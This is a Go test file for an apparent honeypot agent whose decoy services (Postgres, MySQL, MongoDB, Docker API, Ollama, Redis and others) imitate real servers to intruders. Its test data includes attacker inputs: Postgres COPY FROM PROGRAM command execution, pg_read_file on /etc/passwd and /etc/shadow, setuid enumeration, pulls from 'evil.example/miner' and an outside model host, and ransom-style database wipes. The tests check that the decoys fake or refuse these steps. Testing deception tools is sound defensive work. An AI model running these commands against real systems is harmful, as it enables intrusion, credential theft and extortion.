package listener

import (
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/deceptionfield/deceptionfield/agent/internal/wire"
)

// What tools that attack by themselves check a server for before they trust
// it: that what should move has moved, that what it says it did is there when
// they come back, and that it does not say it reached a place it cannot.

func TestMemoryAndLoadMoveAndAgree(t *testing.T) {
	at := time.Unix(1798800000, 0)
	for i := range 400 {
		p := NewPersona(SeedFrom("moves-"+strconv.Itoa(i)), "", at)
		same, loads := 0, map[string]bool{}
		for s := range 120 {
			now := at.Add(time.Duration(s) * time.Second)
			m, next := p.memoryAt(now), p.memoryAt(now.Add(time.Second))
			if m == next {
				same++
			}
			if m.free <= 0 || m.used <= 0 || m.available > m.total || m.free+m.used+m.buffers+m.cached != m.total {
				t.Fatalf("persona %d: %+v", i, m)
			}
			if m.total != p.memoryAt(at).total {
				t.Fatalf("persona %d: the memory it has changes", i)
			}
			load := strings.Fields(p.loadAt(now, 900))
			for _, v := range load[:3] {
				if !regexp.MustCompile(`^0\.\d\d$`).MatchString(v) {
					t.Fatalf("persona %d: load %v", i, load)
				}
			}
			loads[load[0]] = true
		}
		if same > 6 || len(loads) < 2 {
			t.Fatalf("persona %d: memory stood still %d of 120 seconds, %d loads", i, same, len(loads))
		}
	}
}

func TestTheShellsProcMovesInOneSession(t *testing.T) {
	sh, _ := shellOf("web-1")
	first, _ := sh.run("cat /proc/meminfo /proc/uptime")
	time.Sleep(250 * time.Millisecond)
	second, _ := sh.run("cat /proc/meminfo /proc/uptime")
	if first == second || strings.Split(first, "\n")[0] != strings.Split(second, "\n")[0] {
		t.Fatalf("%q\n%q", first, second)
	}
	// free and /proc/meminfo, asked at one moment, tell of one memory.
	for range 50 {
		out, _ := sh.run("free; cat /proc/meminfo")
		f, free := strings.Fields(out), regexp.MustCompile(`MemFree: +(\d+)`).FindStringSubmatch(out)
		if at := slices.Index(f, "Mem:"); f[at+3] == free[1] {
			return
		}
	}
	t.Fatal("free and /proc/meminfo never agree")
}

func TestFindFindsWhatItIsAskedFor(t *testing.T) {
	sh, _ := shellOf("web-1")
	run := func(line string) string { out, _ := sh.run(line); return strings.ReplaceAll(out, "\r\n", "\n") }
	suid := linesOf(run("find / -perm -4000 -type f 2>/dev/null"))
	if len(suid) < 7 || len(suid) > 20 || !slices.Contains(suid, "/usr/bin/sudo") || slices.Contains(suid, "/usr/bin/cat") {
		t.Fatalf("setuid programs: %q", suid)
	}
	if again := linesOf(run("find / -perm -u=s -type f")); !slices.Equal(again, suid) {
		t.Fatalf("by letters: %q", again)
	}
	// Something wrote to this host within the last hours, or nobody lives here.
	if fresh := run("find /var/log -type f -mtime -0.1"); !strings.Contains(fresh, "/var/log/auth.log") || !strings.Contains(fresh, "/var/log/syslog") {
		t.Fatalf("fresh files: %q", fresh)
	}
	if old := run("find /etc -type f -mmin -60"); old != "" {
		t.Fatalf("files of the installation are new: %q", old)
	}
	for line, want := range map[string]string{
		"find / -maxdepth 1 -name 'e*'":                     "/etc\n",
		"find /etc -name passwd -o -name hosts":             "/etc/hosts\n/etc/passwd\n",
		"find /etc -maxdepth 1 -type f ! -name '*s*'":       "/etc/crontab\n/etc/group\n",
		"find /etc -name hostname -exec cat {} \\;":         sh.host + "\n",
		"find /nowhere -name x":                             "find: '/nowhere': No such file or directory\n",
		"find / -frobnicate":                                "find: unknown predicate `-frobnicate'\n",
		"touch /tmp/a; find /tmp -type f -newer /etc/hosts": "/tmp/a\n",
		"find /tmp -name a -delete; find /tmp -type f":      "",
		"find /home -user root -type f":                     "",
	} {
		if got := run(line); got != want {
			t.Errorf("%s: %q, not %q", line, got, want)
		}
	}
}

// from talks to addr from another address of this host.
func from(t *testing.T, local, addr, raw string) string {
	t.Helper()
	d := net.Dialer{Timeout: 2 * time.Second, LocalAddr: &net.TCPAddr{IP: net.ParseIP(local)}}
	c, err := d.Dial("tcp", addr)
	if err != nil {
		t.Skip("this system has one loopback address: ", err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(6 * time.Second))
	io.WriteString(c, raw)
	out, _ := io.ReadAll(c)
	return string(out)
}

// Every protocol either keeps what a visitor changed (done: what they do, then
// ask in a new connection, and what the answer holds), or takes no change.
var (
	closing = "Connection: close"
	lasting = map[string]struct{ do, ask, holds, lacks string }{
		"telnet":    {"root\r\nx\r\necho hello > /tmp/mark; mkdir /opt/new\r\nexit\r\n", "root\r\nx\r\ncat /tmp/mark; ls /opt\r\nexit\r\n", "\r\nhello\r\nnew\r\n", ""},
		"redis":     {"*3\r\n$3\r\nSET\r\n$4\r\nmark\r\n$5\r\nhello\r\n*1\r\n$4\r\nQUIT\r\n", "*2\r\n$3\r\nGET\r\n$4\r\nmark\r\n*1\r\n$4\r\nQUIT\r\n", "$5\r\nhello\r\n", ""},
		"memcached": {"set mark 7 0 5\r\nhello\r\ndelete config\r\nquit\r\n", "get mark config\r\nquit\r\n", "VALUE mark 7 5\r\nhello\r\nEND", "role"},
		"docker-api": {httpRequest("POST", "/images/create?fromImage=busybox", "", closing), httpRequest("POST", "/containers/create?name=mark", `{"Image":"busybox","Cmd":["id"]}`) +
			httpRequest("POST", "/containers/mark/start", "") + httpRequest("GET", "/containers/json?all=1", "") + httpRequest("GET", "/containers/mark/logs?stdout=1", "", closing),
			"uid=0(root)", "No such"},
		"ollama": {httpRequest("POST", "/api/copy", `{"source":"llama3.1:8b","destination":"mark"}`) + httpRequest("POST", "/api/copy", `{"source":"qwen2.5-coder:7b","destination":"mark"}`, closing), httpRequest("GET", "/api/tags", "", closing), `"name":"mark:latest"`, ""},
		"elasticsearch": {httpRequest("PUT", "/mark/_doc/1", `{"btc":"send"}`) + httpRequest("DELETE", "/%INDEX%", "", closing),
			httpRequest("GET", "/_cat/indices", "") + httpRequest("GET", "/mark/_search", "", closing), `{"btc":"send"}`, "%INDEX%"},
		"comfyui": {httpRequest("POST", "/prompt", `{"prompt":{"1":{"class_type":"KSampler","inputs":{}}}}`, closing), httpRequest("GET", "/queue", "", closing), `"class_type":"KSampler"`, ""},
		"mqtt":    {"\x10\x0d\x00\x04MQTT\x04\x02\x00\x3c\x00\x01a" + "\x31\x0b\x00\x04markhello" + "\xe0\x00", "\x10\x0d\x00\x04MQTT\x04\x02\x00\x3c\x00\x01b" + "\x82\x06\x00\x01\x00\x01#\x00" + "\xe0\x00", "\x00\x04markhello", ""},
		"pop3":    {"USER a\r\nPASS b\r\nDELE 1\r\nDELE 2\r\nQUIT\r\n", "USER a\r\nPASS b\r\nLIST\r\nQUIT\r\n", "messages:", "%MAILS%"},
	}
	// The databases speak in binary: TestTheSQLDecoysKeepATable and
	// TestMongoDBIsWipedForWhoWipedIt.
	keptElsewhere = []string{"mysql", "postgres", "mongodb"}
	takesNone     = map[string]string{
		"ssh": "a shell of its own for who has a planted password: TestSSHLetsAPlantedPasswordIn", "smb": "a share lists nothing, and a file is there for its connection", "rdp": "lets nobody in", "ldap": "lets nobody in", "mssql": "lets nobody in",
		"vnc": "lets nobody in", "ftp": "no data connection ever opens", "snmp": "refuses every community", "git": "refuses every repository", "kube-api": "refuses every request",
		"openai-api": "has nothing to change", "sip": "keeps no registration", "ipp": "a job is printed and gone", "dicom": "stores nothing it confirms", "hl7": "gives no message back",
		"adb": "its commands that change something fail or say nothing", "tr069": "gives no value back", "smtp": "a mail is taken and gone", "http": "serves what the plan says",
		"https": "serves what the plan says", "tcp": "says a line", "file": "no network", "decoy-host": "no service", "poison-watch": "no service",
	}
)

func TestEveryProtocolKeepsItsWordOrGivesNone(t *testing.T) {
	for _, protocol := range append(slices.Clone(Protocols()), "http", "https", "tcp") {
		_, a := lasting[protocol]
		_, b := takesNone[protocol]
		if c := slices.Contains(keptElsewhere, protocol); !a && !b && !c {
			t.Errorf("%s: does it keep what a visitor changes? Say so here", protocol)
		}
	}
}

func TestWhatADecoySaysItDidIsThereOnTheNextConnection(t *testing.T) {
	for protocol, c := range lasting {
		t.Run(protocol, func(t *testing.T) {
			t.Parallel()
			m := &wire.Manifest{SchemaVersion: 1, Assets: map[string]string{}, Listeners: []wire.Listener{{ID: "decoy", Protocol: protocol, Port: intPtr(0)}}}
			e, _ := start(t, m, 1, func(e *Engine) { e.SetDetail(true); e.SetCapture(2, "research") })
			who := e.who()
			fill := strings.NewReplacer("%INDEX%", esIndices(who)[0].name,
				"%MAILS%", fmt.Sprintf("+OK %d messages", len(popMessages(who)))).Replace
			addr := e.addr("decoy")
			before := exchange(t, addr, fill(c.ask))
			if c.holds != "messages:" && strings.Contains(before, c.holds) {
				t.Fatalf("there before anybody did it: %q", before)
			}
			exchange(t, addr, fill(c.do))
			after := exchange(t, addr, fill(c.ask))
			if !strings.Contains(after, c.holds) || c.lacks != "" && strings.Contains(after, fill(c.lacks)) {
				t.Errorf("gone, or not done: %q", after)
			}
			// Nobody is served what somebody else left.
			if other := from(t, "127.0.0.2", addr, fill(c.ask)); c.holds != "messages:" && strings.Contains(other, c.holds) {
				t.Errorf("another visitor sees it: %q", other)
			}
		})
	}
}

func TestTheSQLDecoysKeepATable(t *testing.T) {
	p := fallbackPersona
	params := map[string]string{"user": "app", "database": p.DBs[0]}
	seen := &visitor{}
	pg := func(sql string) string { return string(pgRun(sql, params, p, seen).whole()) }
	my := func(sql string) string {
		return string(mysqlAnswer(sql, "8.4.3", "app@10.0.0.9", p.DBs[0], mysqlStyle{noEOF: true}, p, seen))
	}
	for i, c := range []struct {
		ask       func(string) string
		sql, want string
	}{
		{pg, "SELECT 1", "SELECT 1\x00"}, {pg, "select 6*7 as answer", "42"}, {pg, "SELECT * FROM proof", `relation "proof" does not exist`},
		{pg, "CREATE TABLE proof (id int, line text)", "CREATE TABLE\x00"}, {pg, "CREATE TABLE proof (id int)", "already exists"},
		{pg, "INSERT INTO proof (id, line) VALUES (1, 'it''s, me'), (2, 'two')", "INSERT 0 2\x00"}, {pg, "SELECT line FROM proof WHERE id = 1", "it's, me"},
		{pg, "UPDATE proof SET line = 'three' WHERE id = 2", "UPDATE 1\x00"}, {pg, "SELECT count(*) FROM proof WHERE line LIKE 'th%'", "1"},
		{pg, "SELECT colour FROM proof", `column "colour" does not exist`},
		{pg, "CREATE TABLE cmd_exec(cmd_output text)", "CREATE TABLE\x00"}, {pg, "COPY cmd_exec FROM PROGRAM 'id; hostname'", "COPY 2\x00"},
		{pg, "SELECT * FROM cmd_exec", "uid="}, {pg, "SELECT pg_read_file('/etc/passwd')", "root:x:0:0"}, {pg, "SELECT pg_read_file('/etc/shadow')", "Permission denied"},
		{pg, "SELECT pg_read_file('/no')", "No such file"}, {pg, "DROP TABLE proof", "DROP TABLE\x00"}, {pg, "SELECT * FROM proof", "does not exist"},
		{my, "SHOW TABLES", "cmd_exec"}, {my, "select 1", "1"}, {my, "create table m (a int, b text)", "\x00\x00\x00\x02\x00\x00\x00"}, {my, "insert into m values (1,'x'),(2,'y')", "\x00\x02\x00\x02"},
		{my, "select b from m order by a desc limit 1", "y"}, {my, "select * from nothing", "doesn't exist"}, {my, "drop table m", "\x00\x00\x00"}, {my, "describe cmd_exec", "cmd_output"},
		{my, "grant all on *.* to x", "GRANT command denied"},
	} {
		if got := c.ask(c.sql); !strings.Contains(got, c.want) {
			t.Errorf("%d %s: %q has no %q", i, c.sql, got, c.want)
		}
	}
	// Nothing grows without end.
	for range 3000 {
		pg("INSERT INTO cmd_exec VALUES ('" + strings.Repeat("x", 200) + "')")
	}
	if size := seen.sql.size; size > visitorText {
		t.Errorf("%d characters kept", size)
	}
}

func TestPsqlSeesATableItMade(t *testing.T) {
	if _, err := exec.LookPath("psql"); err != nil {
		t.Skip("no psql")
	}
	addr, _ := protoEngine(t, "postgres", "research")
	_, port, _ := net.SplitHostPort(addr)
	run := func(sql string) string {
		cmd := exec.Command("psql", "-h", "127.0.0.1", "-p", port, "-U", "admin", "-d", "prod", "-w", "-At", "-c", sql)
		cmd.Env = append(os.Environ(), "PGPASSWORD=x", "PGCONNECT_TIMEOUT=3")
		out, _ := cmd.CombinedOutput()
		return strings.TrimSpace(string(out))
	}
	for _, c := range [][2]string{{"select 1", "1"}, {"create table a(b text, c int)", "CREATE TABLE"}, {"insert into a values ('x', 5), (null, 6)", "INSERT 0 2"},
		{"select * from a", "x|5\n|6"}, {"drop table a", "DROP TABLE"}, {"select * from a", `ERROR:  relation "a" does not exist`}} {
		if got := run(c[0]); got != c[1] {
			t.Errorf("%s: %q, not %q", c[0], got, c[1])
		}
	}
}

func TestMongoDBIsWipedForWhoWipedIt(t *testing.T) {
	p, seen := fallbackPersona, &visitor{}
	db := p.DBs[0]
	do := func(command, coll string, more ...[]byte) string {
		return string(seen.mongoDoes(p, strings.ToLower(command), db, coll, bsonFields(bsonDoc(append([][]byte{bsonString(command, coll)}, more...)...))))
	}
	theirs := mongoCollections(p, db)[0]
	if got := do("find", theirs); strings.Count(got, "email") != mongoBatch {
		t.Fatalf("a first batch of %d", strings.Count(got, "email"))
	}
	var id int64
	for id = range seen.mongo.open {
	}
	next := string(seen.mongoDoes(p, "getmore", db, "", bsonFields(bsonDoc(bsonInt64("getMore", id)))))
	if strings.Count(next, "email") != mongoBatch || strings.Contains(next, "firstBatch") {
		t.Fatalf("the next batch: %d", strings.Count(next, "email"))
	}
	do("dropDatabase", "")
	if got := string(seen.mongoDoes(p, "listdatabases", "admin", "", nil)); strings.Contains(got, db) || !strings.Contains(got, p.DBs[1]) {
		t.Fatalf("after the drop: %q", got)
	}
	do("insert", "READ_ME", bsonArray("documents", bsonDoc(bsonString("note", "pay"))))
	if got := do("find", "READ_ME"); !strings.Contains(got, "pay") {
		t.Fatalf("the note is gone: %q", got)
	}
	if got := do("listCollections", ""); !strings.Contains(got, "READ_ME") || strings.Contains(got, theirs) {
		t.Fatalf("collections: %q", got)
	}
}

// A decoy has no way out. It must not say that it fetched something from the
// visitor's own server, which they can check.
func TestNoDecoySaysItReachedTheVisitorsServer(t *testing.T) {
	addr, rec := protoEngine(t, "ollama", "research")
	got := exchange(t, addr, httpRequest("POST", "/api/pull", `{"name":"203.0.113.9:5000/evil/model"}`, closing))
	if strings.Contains(got, `"success"`) || !strings.Contains(got, "network is unreachable") {
		t.Errorf("%q", got)
	}
	if s := rec.next(t).Detail.Session; s == nil || s.Exploit != "ai-model-tampering" || len(s.URLs) != 1 {
		t.Errorf("%+v", s)
	}
	addr, _ = protoEngine(t, "docker-api", "research")
	got = exchange(t, addr, httpRequest("POST", "/images/create?fromImage=evil.example/miner&tag=1", "", closing))
	if !strings.Contains(got, "500 Internal") || !strings.Contains(got, "lookup evil.example") {
		t.Errorf("%q", got)
	}
}

func TestTheModelServerTakesTheTimeItSaysItTook(t *testing.T) {
	paceOne = time.Millisecond
	defer func() { paceOne = time.Microsecond }()
	m := &wire.Manifest{SchemaVersion: 1, Assets: map[string]string{}, Listeners: []wire.Listener{{ID: "decoy", Protocol: "ollama", Port: intPtr(0)}}}
	e, _ := start(t, m, 1, func(e *Engine) { e.SetDetail(true); e.SetCapture(2, "research") })
	who := e.who()
	body := `{"model":"` + ollamaModels[who.Models][0].name + `","prompt":"hi","stream":%s}`
	for _, stream := range []string{"false", "true"} {
		began := time.Now()
		got := exchange(t, e.addr("decoy"), httpRequest("POST", "/api/generate", fmt.Sprintf(body, stream), closing))
		took := time.Since(began)
		said := regexp.MustCompile(`"total_duration":(\d+)`).FindStringSubmatch(got)
		if said == nil {
			t.Fatalf("%q", got)
		}
		n, _ := strconv.Atoi(said[1])
		if d := time.Duration(n); took < 250*time.Millisecond || d > took*13/10 || d < took*6/10 {
			t.Errorf("stream %s: took %s and says %s", stream, took, d)
		}
		if words := strings.Count(got, `"done":false`); stream == "true" && words < 5 || stream == "false" && words > 0 {
			t.Errorf("stream %s: %d pieces", stream, words)
		}
	}
}

// Behind a proxy everybody has one address: what one leaves the next must not
// find, and what takes several connections works as far as it can.
func TestBehindAProxyNothingIsKept(t *testing.T) {
	for protocol, c := range lasting {
		if c.holds == "messages:" || protocol == "docker-api" {
			continue
		}
		m := &wire.Manifest{SchemaVersion: 1, Assets: map[string]string{}, Listeners: []wire.Listener{{ID: "decoy", Protocol: protocol, Port: intPtr(0)}}}
		e, _ := start(t, m, 1, func(e *Engine) { e.SetDetail(true); e.SetCapture(2, "research"); e.SetShared(true) })
		fill := strings.NewReplacer("%INDEX%", esIndices(e.who())[0].name).Replace
		exchange(t, e.addr("decoy"), fill(c.do))
		if got := exchange(t, e.addr("decoy"), fill(c.ask)); strings.Contains(got, c.holds) {
			t.Errorf("%s: the next visitor is served what the last one left: %q", protocol, got)
		}
	}
	m := &wire.Manifest{SchemaVersion: 1, Assets: map[string]string{}, Listeners: []wire.Listener{{ID: "decoy", Protocol: "docker-api", Port: intPtr(0)}}}
	e, _ := start(t, m, 1, func(e *Engine) { e.SetDetail(true); e.SetCapture(2, "research"); e.SetShared(true) })
	if got := exchange(t, e.addr("decoy"), httpRequest("POST", "/containers/create", `{"Image":"alpine","Cmd":["id"]}`, closing)); !strings.Contains(got, "201 Created") {
		t.Errorf("%q", got)
	}
	if got := exchange(t, e.addr("decoy"), httpRequest("POST", "/containers/0123456789ab/start", "", closing)); !strings.Contains(got, "204 No Content") {
		t.Errorf("%q", got)
	}
}

func TestVisitorsAreBoundedAndForgotten(t *testing.T) {
	var vs visitors
	now := time.Now()
	first := vs.of("first", now)
	if vs.of("first", now.Add(time.Hour)) != first {
		t.Fatal("forgotten within the hour")
	}
	for i := range 3 * visitorsMax {
		vs.of(fmt.Sprint(i), now.Add(2*time.Hour+time.Duration(i)*time.Second))
	}
	if len(vs.by) != visitorsMax {
		t.Fatalf("%d visitors", len(vs.by))
	}
	if vs.of("first", now.Add(3*time.Hour)) == first {
		t.Fatal("the one unseen longest was kept")
	}
	late := vs.of("first", now.Add(4*time.Hour))
	if vs.of("first", now.Add(4*time.Hour+visitorKeeps)) == late {
		t.Fatal("kept for longer than it says")
	}
}

func FuzzSQL(f *testing.F) {
	for _, q := range []string{"select a, b as c from users where id = 1 and name like '%x' order by id desc limit 2, 3", "insert into t (a) values (1), ('x''y')",
		"create table t (a int, b text)", "update settings set value = 'x' where name = 'y'", "copy t from program 'id'", "select 1+1, 'x' as y", "delete from users"} {
		f.Add(q)
	}
	f.Fuzz(func(t *testing.T, q string) {
		seen := &visitor{}
		pgRun(q, map[string]string{}, fallbackPersona, seen).whole()
		answer := mysqlAnswer(q, "8.4.3", "a@b", fallbackPersona.DBs[0], mysqlStyle{}, fallbackPersona, seen)
		mysqlBinary(answer, mysqlStyle{})
		mysqlPrepared(1, q, answer, mysqlStyle{})
		mysqlGiven(q, []byte(q))
		pgGiven(q, []byte(q))
	})
}
